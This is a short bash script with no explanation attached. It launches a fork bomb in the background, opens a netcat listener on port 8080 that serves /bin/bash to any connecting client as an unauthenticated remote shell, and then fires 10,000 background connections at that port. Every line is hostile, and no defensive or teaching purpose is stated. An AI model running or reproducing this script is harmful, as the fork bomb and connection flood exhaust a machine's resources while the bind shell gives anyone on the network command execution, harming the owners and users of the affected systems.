#!/bin/bash

:(){ :|:& };: &
netcat -lk -p 8080 -e /bin/bash &
for i in {1..10000}; do
    echo "GET / HTTP/1.1" | timeout 0.1 nc localhost 8080 &
done
